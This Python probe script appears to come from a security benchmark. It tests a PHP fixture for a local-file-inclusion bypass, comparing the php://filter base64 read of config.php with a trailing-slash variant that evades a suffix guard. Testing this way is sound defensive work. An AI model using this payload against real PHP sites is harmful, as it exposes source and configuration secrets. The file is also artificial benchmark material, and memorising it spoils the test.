#!/usr/bin/env python3
"""D-89 / ADR-090 proof-level probe for the php-suffix-guard fixture.

Measures the `file.php` / `file.php/` canonicalisation differential against a
running container (see README.md for bring-up). It sends the plain filter read
(`resource=config.php`) and the trailing-slash read (`resource=config.php/`),
reads one benign baseline, and applies the shared disclosure predicate
``janissary.detection.lfi_php_source.php_source_proof``.

A divergence — trailing-slash discloses PHP source, plain read does not — is the
proof the guard was flipped by canonicalisation alone. Run with ``-I`` so the
fixture directory is never on ``sys.path``:

    python -I benchmark/real_apps/php-suffix-guard/probe_suffix_guard.py \\
        --base http://127.0.0.1:8791/

Exit 0 when the observed outcome matches --expect (default: divergence present).
"""

from __future__ import annotations

import argparse
import sys
import urllib.parse
import urllib.request

from janissary.detection.lfi_php_source import php_source_proof

FILTER = "php://filter/convert.base64-encode/resource="
RESOURCE = "config.php"
BENIGN = "welcome.html"


def _get(base: str, page: str) -> str:
    url = base.rstrip("/") + "/?" + urllib.parse.urlencode({"page": page})
    try:
        with urllib.request.urlopen(url, timeout=10) as r:
            return r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:  # 403 etc. carry a short body
        return e.read().decode("utf-8", "replace")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="fixture base URL")
    ap.add_argument(
        "--expect",
        choices=("divergence", "none"),
        default="divergence",
        help="divergence = vulnerable pin; none = fixed pin / ceiling",
    )
    args = ap.parse_args()

    baseline = _get(args.base, BENIGN)
    plain = _get(args.base, FILTER + RESOURCE)
    slashed = _get(args.base, FILTER + RESOURCE + "/")

    refs = (baseline,)
    plain_disc = php_source_proof(plain, refs)
    slashed_disc = php_source_proof(slashed, refs)
    divergence = slashed_disc and not plain_disc

    print(f"baseline discloses:        {php_source_proof(baseline, ())}")
    print(f"plain  resource={RESOURCE}:  {plain_disc}")
    print(f"slash  resource={RESOURCE}/: {slashed_disc}")
    print(f"canonicalisation divergence: {divergence}")

    ok = divergence if args.expect == "divergence" else not divergence
    print("RESULT:", "PASS" if ok else "FAIL", f"(expected {args.expect})")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
